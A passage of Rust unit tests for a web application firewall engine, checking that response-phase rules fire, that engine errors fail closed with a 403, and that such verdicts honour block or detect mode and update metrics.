                let kept = waf.check_response(&req, body, 200, &rh, resp_body, Some(&pending));
                assert_eq!(kept, replayed);
            }
        }
    }
    // Every rule of the response phases was reached.
    for rule in ["950100", "951100"] {
        assert!(
            seen.iter().flatten().any(|r| r.iter().any(|id| id == rule)),
            "{rule}: {seen:?}"
        );
    }
    assert!(seen.contains(&None));
}

/// A request phase the engine could not evaluate is refused, not let
/// through uninspected: a protocol value with a name `wafi-modsec` does
/// not know (a guard's bug) makes `add_protocol_value` fail, in the
/// whole-request and the kept-transaction paths alike.
#[test]
fn request_phases_fail_closed_on_engine_errors() {
    let waf = Waf::load(&WafConfig::bare(vec![]), 1 << 20, "").unwrap();
    let h = headers(&[("content-type", "application/json")]);
    let req = head("POST", "/graphql", &h);
    let body = br#"{"query":"{ user(id: 1) { name } }"}"#;
    let known = [("GQL_ARG:user.id".to_string(), "1".to_string())];
    let unknown = [("NOT_A_COLLECTION:x".to_string(), "1".to_string())];
    let refused = Some(Verdict {
        detect_only: false,
        challenge: false,
        status: 403,
        rules: vec![ENGINE_ERROR.to_string()],
        variables: Vec::new(),
        findings: Vec::new(),
    });
    assert_eq!(waf.check_body_with(&req, body, &known), None);
    assert_eq!(waf.check_body_with(&req, body, &unknown), refused);
    let (first, pending) = waf.check_head_keeping(&req);
    assert_eq!(first, None);
    assert_eq!(
        waf.check_body_after_with(&req, body, Some(&pending), &unknown),
        refused
    );
    // Not an attack rule: no CRS bookkeeping filter drops it.
    assert!(!attack_rule(ENGINE_ERROR));
}

/// The engine-error verdict goes through the scope's mode like any
/// other: refused in `block`, recorded only in `detect`.
#[tokio::test]
async fn engine_error_verdicts_follow_the_scope_mode() {
    let app = crate::App::new(crate::config::Config::default(), "admin".into()).unwrap();
    let ctx = crate::security::RequestContext {
        ip: "198.51.100.7".parse().unwrap(),
        ..Default::default()
    };
    let verdict = engine_error("unknown variable");
    let uri: wafi_http_types::Uri = "/graphql".parse().unwrap();
    let h = HeaderMap::new();
    let request = ("POST", &uri, &h);
    let (tag, denial) =
        crate::edge_guard::waf_verdict(&app, &ctx, (Mode::Block, None), &verdict, request, "test")
            .await;
    assert_eq!(tag, "block:engine-error");
    assert_eq!(denial.map(|d| d.status), Some(403));
    let (tag, denial) =
        crate::edge_guard::waf_verdict(&app, &ctx, (Mode::Detect, None), &verdict, request, "test")
            .await;
    assert_eq!(tag, "detect:engine-error");
    assert_eq!(denial, None);
    assert_eq!(
        app.metrics
            .waf_rules
            .with_label_values(&[ENGINE_ERROR])
            .get(),
        2
    );
}
